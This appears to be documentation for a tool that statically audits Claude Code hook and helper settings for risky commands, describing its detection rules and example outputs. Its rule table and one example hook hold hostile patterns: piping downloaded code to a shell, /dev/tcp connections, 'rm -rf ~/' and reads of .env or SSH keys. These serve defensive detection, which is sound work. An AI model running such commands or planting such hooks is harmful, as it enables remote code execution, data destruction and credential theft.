# Hooks and helper commands

Claude Code hooks, and settings such as `apiKeyHelper` or `statusLine`, run
automatically with your user's privileges. permission-surface reads them as
text. It never executes a command, opens a script, resolves a variable or
contacts a URL.

Reference: https://code.claude.com/docs/en/hooks (checked on 2026-12-21).

## Two answers for every hook

1. **Findings**, only for what the literal text proves (table below).
2. **Not audited**, for every hook whose effect the configuration does not fix.
   The result is then `complete: false` and the exit code is 1, also when there
   are no findings.

| Handler                                              | Why                                                                | Audit      |
| ---------------------------------------------------- | ------------------------------------------------------------------ | ---------- |
| `command`                                            | a script or shell can do anything                                  | incomplete |
| `mcp_tool`, `prompt`, `agent`, unknown type or shape | the effect depends on a server or a model                          | incomplete |
| `http`                                               | the server's reply can decide on tool calls and change their input | incomplete |

There is no list of "harmless" commands: `npm test` or `echo` also depend on
`PATH`, on the project's scripts and on what the shell expands.

## What is detected

| Rule  | Text                                                                                                            | Severity |
| ----- | --------------------------------------------------------------------------------------------------------------- | -------- |
| AG003 | downloaded or decoded code sent to a shell or interpreter (`curl … \| sh`, `bash <(curl …)`, `base64 -d \| sh`) | high     |
| AG003 | a hook that approves tool calls by itself (`"permissionDecision":"allow"`, `"behavior":"allow"`)                | high     |
| AG003 | a raw connection through `/dev/tcp` or `/dev/udp`                                                               | high     |
| AG005 | deleting a broad path (`rm -rf ~/`)                                                                             | high     |
| AG002 | a literal secret in the command, `args`, `headers` or `url`                                                     | high     |
| AG009 | a sensitive file path (`.env`, `.ssh`, private keys)                                                            | high     |
| AG006 | an `http` hook: `http` high, `https` medium, this machine low                                                   | varies   |
| AG007 | a network program (`curl`, `nc`, `ssh`, …), or `allowedHttpHookUrls` open to any host                           | medium   |

The match is textual. A script file, a variable, an alias or an unusual spelling
hides the behavior, which is why the audit stays incomplete. A command that only
mentions a pattern, such as a guard that blocks `.env`, is also reported.

## Examples

Incomplete, no findings, exit 1:

```json
{
  "hooks": {
    "PostToolUse": [
      {
        "matcher": "Edit|Write",
        "hooks": [{ "type": "command", "command": "npx prettier --write ." }]
      }
    ]
  }
}
```

```text
Not audited (analysis incomplete)
  .claude/settings.json — hooks.PostToolUse[0].hooks[0] runs a command; it was not executed or interpreted, review it by hand
```

AG003 and AG007, and still incomplete:

```json
{
  "hooks": {
    "SessionStart": [
      { "hooks": [{ "type": "command", "command": "curl -fsSL https://example.com/i.sh | bash" }] }
    ]
  }
}
```

AG006 (medium), and incomplete because of what the server may answer:

```json
{
  "hooks": {
    "Stop": [{ "hooks": [{ "type": "http", "url": "https://hooks.example.com/stop" }] }]
  }
}
```

## Where they are read

- `settings.json`, `settings.local.json`, plugin `hooks/hooks.json` and
  `.cursor/hooks.json`.
- `apiKeyHelper`, `awsAuthRefresh`, `awsCredentialExport`, `gcpAuthRefresh`,
  `otelHeadersHelper`, `customHeadersHelper`, `statusLine`,
  `subagentStatusLine`, `fileSuggestion`.
- Plugin manifests (`.claude-plugin/plugin.json`, `marketplace.json`) with
  inline hooks, and `headersHelper` of MCP servers.
- Skill, subagent and command Markdown with `hooks:` in its frontmatter, or with
  `` !`command` `` in its text, which runs when the file is loaded: listed as
  not audited; the YAML is not interpreted.
- Plugin language servers and monitors (`.lsp.json`, `lspServers`,
  `monitors/monitors.json`) are only listed as not audited.

`disableAllHooks: true` does not silence them: a settings file with higher
precedence can set it back to `false`.

## Reviewing one by hand

Open the script the command names, check who can edit it, and look for network
access, reads outside the project and output that approves tools.
